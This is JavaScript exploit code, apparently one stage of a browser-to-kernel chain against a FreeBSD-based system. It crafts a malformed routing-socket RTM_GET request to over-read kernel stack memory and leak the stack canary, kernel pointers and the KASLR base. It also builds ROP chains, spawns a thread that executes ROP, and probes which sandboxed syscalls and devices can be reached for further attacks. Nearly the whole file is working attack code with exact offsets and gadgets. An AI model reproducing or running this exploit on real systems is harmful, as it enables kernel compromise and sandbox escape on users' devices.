function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

//#region RTM_GET stack over-read (Finding 12 / FreeBSD-SA-26:05.route)
//
// Unprivileged PF_ROUTE RTM_GET. RTA_AUTHOR (slot 6) is echoed verbatim from the
// request into the reply: route_output rebuilds only rti_info[0..3] and touches
// [4]/[5]/[7] solely when RTA_IFP|RTA_IFA is requested, so [6] keeps our pointer.
// For an AF_INET6 sockaddr rtsock_msg_buffer copies only 0x1c bytes into a
// 128-byte stack buffer, then bcopy's SA_SIZE(sa_len) bytes out of it. sa_len=0xff
// -> SA_SIZE=0x100 -> 128 bytes of adjacent kernel stack (canary at +0x80, then a
// saved return into kernel text, then heap pointers) land in the AUTHOR sockaddr.
//
// native_syscall cannot run from a JS helper (its stack capture is depth-sensitive
// and only lands cleanly in the capture passes), so the syscalls run as a returned
// ROP plan via the proven pivot. socket()'s fd is patched into write()/recvfrom()
// by build_call_sequence (fd forwarding). poc_main then reads the reply straight
// out of the stage with stage_view (no native call needed).
const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98; // sizeof(struct rt_msghdr)
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
// SOL_SOCKET (0xffff) is defined in core.js.
const SO_USELOOPBACK = 0x40; // route_output only replies to the sender when this is set
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SETSOCKOPT = 0x69;
const SYS_SOCKET = 0x61;
const SYS_NANOSLEEP = 0xf0;
const SYS_GET_PROC_TYPE_INFO = 612; // narg=1: get_proc_type_info(buf); self, no pid
const SYS_STAT = 0xbc; // 188: stat(path, statbuf); namei only, no driver open
const SYS_BLOCKPOOL_OPEN = 653; // narg=1: blockpool_open(flags); flags 0 benign, no cap check
const SYS_THR_NEW = 0x1c7; // 455: thr_new(thr_param*, size<=0x68); no cred gate
const SYS_THR_EXIT = 0x1af; // 431: thr_exit(state*)
const THR_MARKER = 0x5a5a; // child writes this to prove it executed

// KASLR anchor. rtsock_msg_buffer pushes r15 (= &__stack_chk_guard, loaded by
// route_output) which lands at author+0xa8 in the over-read. The guard global's
// unslid address is fixed across 14.0x/14.1x, so slide = leaked_r15 - GUARD_UNSLID
// and it must be 64KB-aligned. Text base = TEXT_BASE_UNSLID + slide.
const GUARD_UNSLID = 0xffffffff83b5c310n;
const TEXT_BASE_UNSLID = 0xffffffff80210000n;

// Result slots (RESULT_OFF + index*8): 0 getpid, 1 socket, 2 setsockopt, 3 write,
// 4 nanosleep, 5 recvfrom.
const SLOT_SOCKET = 1;
const SLOT_SETSOCKOPT = 2;
const SLOT_WRITE = 3;
const SLOT_RECV = 5;
const SLOT_GPTI = 6; // get_proc_type_info appended after the RTM_GET calls
const SLOT_STAT = 7; // stat("/dev/dce") appended after get_proc_type_info
const SLOT_BLOCKPOOL = 8; // blockpool_open(0) appended after stat
const SLOT_THRNEW = 9; // thr_new appended after blockpool_open

let leak_state = null;
let leaked_canary = null; // set once the over-read yields a validated __stack_chk_guard

function build_rtm_get() {
  // The kernel builds the reply in place in the request buffer (no realloc for
  // small messages). The reply write reaches ~0x1e0, so the echoed AUTHOR sockaddr
  // must sit beyond that or its sa_len gets clobbered by the GATEWAY write before
  // slot 6 is emitted. A large RTA_GENMASK sockaddr (slot 3: not family-checked,
  // unused by the GET lookup, zeroed in the reply) pads AUTHOR out to 0x1a8.
  const dst_off = RTM_HDR; // 0x98
  const genmask_off = dst_off + 0x10; // 0xa8
  const author_off = genmask_off + 0x100; // 0x1a8, past the reply write extent
  const author_len = 0xff;
  const msglen = author_off + 0x100; // 0x2a8

  const msg = malloc(msglen);

  // rt_msghdr
  write16(msg + 0x00, msglen); // rtm_msglen (must equal the write length)
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write16(msg + 0x04, 0); // rtm_index
  write32(msg + 0x08, 0); // rtm_flags
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); // rtm_addrs = 0x49
  write32(msg + 0x14, RTM_SEQ_MAGIC); // rtm_seq

  // DST: sockaddr_in 127.0.0.1 (resolves via the 127/8 route -> reply is built)
  write8(msg + dst_off + 0x00, 0x10); // sin_len
  write8(msg + dst_off + 0x01, AF_INET); // sin_family = 2
  write32(msg + dst_off + 0x04, 0x0100007f); // sin_addr = 127.0.0.1

  // GENMASK pad: oversized, family irrelevant; just consumes request space.
  write8(msg + genmask_off + 0x00, 0xff); // sa_len (SA_SIZE -> 0x100)

  // AUTHOR: sockaddr_in6 :: with oversized sa_len. First 0x1c bytes are a valid
  // sockaddr_in6 so sa6_recoverscope succeeds and sources the over-read from the
  // stack buffer; the declared 0xff forces SA_SIZE(0xff)=0x100 to be copied out.
  write8(msg + author_off + 0x00, author_len); // sin6_len = 0xff
  write8(msg + author_off + 0x01, AF_INET6); // sin6_family = 0x1c
  // sin6_port / flowinfo / addr(::) / scope_id all left zero.

  return { msg, msglen };
}
//#endregion

function poc_run() {
  const backing = native_context.stage.backing;
  const { msg, msglen } = build_rtm_get();
  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4);
  write32(one, 1);
  const ts = malloc(0x10); // timespec: 10ms, lets the route netisr deliver the reply
  write64(ts + 0, 0);
  write64(ts + 8, 10000000);

  // get_proc_type_info(buf): copies in buf[0]=size (must be 0x10), copies out a
  // 0x10 struct {u64 size; u32 value@0x8; u8 cap_flags@0xc}. Self, no pid, no
  // block, no large alloc -> safe to append to the proven RTM_GET chain.
  const gpti = malloc(0x10);
  write64(gpti + 0, 0x10); // required size field
  write64(gpti + 8, 0); // zero the output area we read back

  // stat("/dev/dce", statbuf): namei only (no driver open), non-blocking, so safe
  // to append. Answers Findings 6/7 — is the dce node exposed in the WebKit
  // sandbox devfs? ret 0 = present+accessible, -2 ENOENT = absent, -1/-13 = gated.
  const dce_path = malloc(16);
  const dce_name = '/dev/dce';
  for (let i = 0; i < dce_name.length; i++) write8(dce_path + i, dce_name.charCodeAt(i));
  write8(dce_path + dce_name.length, 0);
  const statbuf = malloc(0x90);

  // ---- thr_new usability probe ----
  // Spawn a child thread that pivots (start_func = pop_rsp gadget) into a stage
  // ROP chain which writes THR_MARKER then thr_exit(0). Confirms thr_new is not
  // nosys'd/gated AND that a spawned thread actually runs ROP without crashing
  // the process — the prerequisite for the F6 create/destroy race. All buffers
  // are stage-absolute (malloc returns absolute addresses), so no mmap ordering
  // problem. Child does no TLS access; tls_base is a valid (zeroed) user buffer.
  const t = native_context.targets;
  const thr_marker = malloc(8);
  write64(thr_marker, 0); // child overwrites with THR_MARKER
  const child_rop = malloc(0x100);
  const child_stack = malloc(0x100);
  const child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0);
  const thr_param = malloc(0x68);
  for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0);

  // child ROP: *(thr_marker)=THR_MARKER ; thr_exit(0)
  let p = child_rop;
  write64(p, t.pop_rdi); p += 8; write64(p, thr_marker); p += 8;
  write64(p, t.pop_rax); p += 8; write64(p, THR_MARKER); p += 8;
  write64(p, t.store_rax); p += 8; // *rdi = rax
  write64(p, t.pop_rax); p += 8; write64(p, SYS_THR_EXIT); p += 8;
  write64(p, t.pop_rdi); p += 8; write64(p, 0); p += 8; // state = NULL
  write64(p, t.syscall_wrapper); p += 8;

  // cpu_set_upcall_kse (0x80c640f0) sets tf_rsp = ((stack_base+stack_size) & ~0xf) - 8.
  // child_stack is 16-aligned and stack_size=0xf0, so the child enters with
  // rsp = child_stack+0xe8; start_func = pop_rsp pops [rsp] into rsp, so the
  // &child_rop pivot pointer must sit at exactly that slot.
  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); // start_func
  write64(thr_param + 0x10, child_stack); // stack_base
  write64(thr_param + 0x18, 0xf0); // stack_size (-> tf_rsp = child_stack+0xe8)
  write64(thr_param + 0x20, child_tls); // tls_base
  write64(thr_param + 0x28, 0x100); // tls_size

  const thr_ts = malloc(0x10); // 30ms, let the child finish before poc_main/teardown
  write64(thr_ts + 0, 0);
  write64(thr_ts + 8, 30000000);

  leak_state = {
    backing,
    reply_off: reply - backing,
    reply_cap,
    msglen,
    gpti_off: gpti - backing,
    thr_marker_off: thr_marker - backing,
  };

  // socket(PF_ROUTE, SOCK_RAW, 0) -> fd forwarded into every later call.
  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  sock.socket = true;
  // setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, &1, 4): required or route_output
  // frees the RTM_GET reply instead of delivering it back to us.
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  opt.fd = true;
  // write(fd, msg, msglen).
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  wr.fd = true;
  // nanosleep(10ms): route_output dispatches the reply via the netisr queue
  // (asynchronous), so give that thread time before we read.
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  // recvfrom(fd, reply, cap, MSG_DONTWAIT, 0, 0); non-blocking so a missing reply
  // cannot hang the kernel thread (and the font engine) inside the pivot.
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]);
  rd.fd = true;
  // get_proc_type_info(gpti): untagged (not fd-forwarded), so arg0 stays = gpti.
  const gpti_call = poc_syscall(SYS_GET_PROC_TYPE_INFO, [gpti]);
  // stat(dce_path, statbuf): untagged, both args static.
  const stat_call = poc_syscall(SYS_STAT, [dce_path, statbuf]);
  // blockpool_open(0): narg=1, no buffer, no cap check -> benign sandbox-reach probe (F1).
  const blockpool_call = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  // thr_new(thr_param, 0x68): spawn the marker-writing child (usability probe).
  const thr_new_call = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  // nanosleep 30ms so the child runs before poc_main reads the marker / teardown.
  const thr_nap = poc_syscall(SYS_NANOSLEEP, [thr_ts, 0]);

  return [sock, opt, wr, nap, rd, gpti_call, stat_call, blockpool_call, thr_new_call, thr_nap];
}

function beacon_hex(tag, bytes, off, len) {
  const end = Math.min(off + len, bytes.length);
  let s = '';
  for (let i = off; i < end; i++) s += bytes[i].toString(16).padStart(2, '0');
  beacon(tag, `off=0x${off.toString(16)}|len=${end - off}|${s}`);
  flush_beacons();
}

// Runs post-pivot from boot.js (stage still live). Pure stage_view reads — the ROP
// plan already ran the syscalls and the kernel wrote the reply into our stage buf.
function poc_main() {
  if (!leak_state) {
    beacon('POC', 'leak_state missing');
    flush_beacons();
    return;
  }
  const s = leak_state;
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(SLOT_SOCKET);
  const opt = slot(SLOT_SETSOCKOPT);
  const wrote = slot(SLOT_WRITE);
  const got = slot(SLOT_RECV);

  beacon('POC', `fd=${fd} setsockopt=${opt} write=${wrote} recv=${got} (want write=0x${s.msglen.toString(16)})`);
  flush_beacons();

  // Cred read (reuses the working chain): get_proc_type_info fills {u32 value@0x8,
  // u8 cap_flags@0xc}. ret=0 means it ran; value/flags describe the WebKit proc's
  // type and capabilities, which gate the class-4/5 findings.
  if (s.gpti_off !== undefined) {
    const gpti_ret = slot(SLOT_GPTI);
    const gval = stage_view.getUint32(s.gpti_off + 8, true) >>> 0;
    const gflags = stage_view.getUint8(s.gpti_off + 0xc);
    beacon('CRED', `get_proc_type_info ret=${gpti_ret} value=0x${gval.toString(16)} cap_flags=0x${gflags.toString(16)}`);
    flush_beacons();
  }

  // /dev/dce reachability (Findings 6/7).
  const dce_ret = slot(SLOT_STAT);
  let dce_verdict;
  if (dce_ret >= 0) dce_verdict = 'PRESENT (node in sandbox devfs, stat ok)';
  else if (dce_ret === -2) dce_verdict = 'ABSENT (ENOENT: not in sandbox devfs)';
  else if (dce_ret === -1 || dce_ret === -13) dce_verdict = 'GATED (EPERM/EACCES)';
  else dce_verdict = 'errno ' + -dce_ret;
  beacon('DCE', `stat(/dev/dce) ret=${dce_ret} -> ${dce_verdict}`);
  flush_beacons();

  // blockpool_open reachability (Finding 1).
  const bp_ret = slot(SLOT_BLOCKPOOL);
  let bp_verdict;
  if (bp_ret >= 0) bp_verdict = 'REACHABLE (handle ' + bp_ret + ')';
  else if (bp_ret === -78) bp_verdict = 'ABSENT (ENOSYS: nosys in sandbox)';
  else if (bp_ret === -1 || bp_ret === -13) bp_verdict = 'GATED (EPERM/EACCES)';
  else bp_verdict = 'REACHABLE (errno ' + -bp_ret + ')';
  beacon('BLOCKPOOL', `blockpool_open(0) ret=${bp_ret} -> ${bp_verdict}`);
  flush_beacons();

  // thr_new usability (prerequisite for the F6 race).
  if (s.thr_marker_off !== undefined) {
    const thr_ret = slot(SLOT_THRNEW);
    const marker = stage_view.getUint32(s.thr_marker_off, true) >>> 0;
    const ran = marker === THR_MARKER;
    beacon(
      'THRNEW',
      `thr_new ret=${thr_ret} marker=0x${marker.toString(16)} child_ran=${ran ? 1 : 0}` +
        ` -> ${thr_ret === 0 && ran ? 'USABLE (child executed ROP)' : thr_ret === 0 ? 'created but child did not run' : 'thr_new failed'}`,
    );
    flush_beacons();
  }
  if (got <= 0) {
    // got<0 is -errno (e.g. -35 EAGAIN: reply not queued; -38 ENOTSUP: no PF_ROUTE).
    return;
  }

  const len = Math.min(got, s.reply_cap);
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = stage_view.getUint8(s.reply_off + i);

  const type = bytes[0x03];
  const errno = stage_view.getInt32(s.reply_off + 0x18, true);
  const addrs = stage_view.getInt32(s.reply_off + 0x0c, true);
  beacon('POC', `reply len=${len} type=${type} errno=${errno} addrs=0x${(addrs >>> 0).toString(16)}`);
  flush_beacons();

  // Locate the echoed AUTHOR sockaddr: starts with sa_len=0xff, family=0x1c.
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (bytes[i] === 0xff && bytes[i + 1] === 0x1c) {
      author = i;
      break;
    }
  }
  if (author < 0) {
    beacon('POC', 'AUTHOR sockaddr not found (over-read may not have fired)');
    flush_beacons();
  } else {
    // +0x00..0x1b: our sockaddr_in6; +0x1c..0xff: leaked kernel stack.
    const hexq = (o) => {
      let s = '';
      for (let k = 7; k >= 0; k--) s += (bytes[o + k] | 0).toString(16).padStart(2, '0');
      return s;
    };
    const nonzero = (o) => {
      for (let k = 0; k < 8; k++) if (bytes[o + k] !== 0) return true;
      return false;
    };
    const is_kptr = (o) => bytes[o + 7] === 0xff && bytes[o + 6] >= 0xf8; // 0xfffff8.. and up

    // rtsock_msg_buffer's own stack guard (local_38) sits at local_b8+0x80, i.e.
    // author+0x80. FreeBSD uses one global __stack_chk_guard for every frame, so a
    // second frame's copy lands at author+0x20 and must match — that is the check.
    const g = author + 0x80;
    const g2 = author + 0x20;
    if (g + 8 <= len) {
      const canary = hexq(g);
      const match = g2 + 8 <= len && hexq(g2) === canary;
      const clean = nonzero(g) && !is_kptr(g);
      if (clean && match) {
        leaked_canary = '0x' + canary;
        globalThis.LEAKED_CANARY = leaked_canary;
      }
      beacon('CANARY', `value=0x${canary}|clean=${clean ? 1 : 0}|frame2match=${match ? 1 : 0}|usable=${clean && match ? 1 : 0}`);
      flush_beacons();
    }

    // Leaked kernel pointers (0xffffff80.. - 0xffffffff..) in the stack region, for
    // KASLR. Require a non-zero low dword so the sockaddr-padding boundary
    // (0xffffffff00000000) is not mistaken for one. Report up to 3.
    let kptrs = 0;
    for (let o = author + 0x20; o + 8 <= len && kptrs < 3; o += 8) {
      const low = bytes[o] | bytes[o + 1] | bytes[o + 2] | bytes[o + 3];
      if (bytes[o + 7] === 0xff && bytes[o + 6] === 0xff && bytes[o + 5] === 0xff && bytes[o + 4] >= 0x80 && low !== 0) {
        beacon('KPTR', `off=0x${o.toString(16)}|value=0x${hexq(o)}`);
        flush_beacons();
        kptrs++;
      }
    }

    // rtsock_msg_buffer frame: buffer = rbp-0xb0 (= author); saved r15 (&guard) at
    // rbp-0x08 = author+0xa8, saved return at rbp+8 = author+0xb8.
    if (author + 0xb8 + 8 <= len) {
      beacon('RETADDR', `fw=${FW_VERSION}|value=0x${hexq(author + 0xb8)}`);
      flush_beacons();
    }
    if (author + 0xa8 + 8 <= len) {
      const r15 = BigInt('0x' + hexq(author + 0xa8));
      const slide = r15 - GUARD_UNSLID;
      const aligned = (slide & 0xffffn) === 0n && slide > 0n;
      if (aligned) {
        globalThis.KERNEL_SLIDE = slide;
        globalThis.KERNEL_BASE = TEXT_BASE_UNSLID + slide;
      }
      beacon('KBASE', `slide=0x${slide.toString(16)}|base=0x${(TEXT_BASE_UNSLID + slide).toString(16)}|aligned=${aligned ? 1 : 0}`);
      flush_beacons();
    }

    for (let o = 0; o < 0x100 && author + o < len; o += 0x20) beacon_hex('LEAK_AUTHOR', bytes, author + o, 0x20);
  }

  for (let o = 0; o < len; o += 0x20) beacon_hex('LEAK_REPLY', bytes, o, 0x20);
}
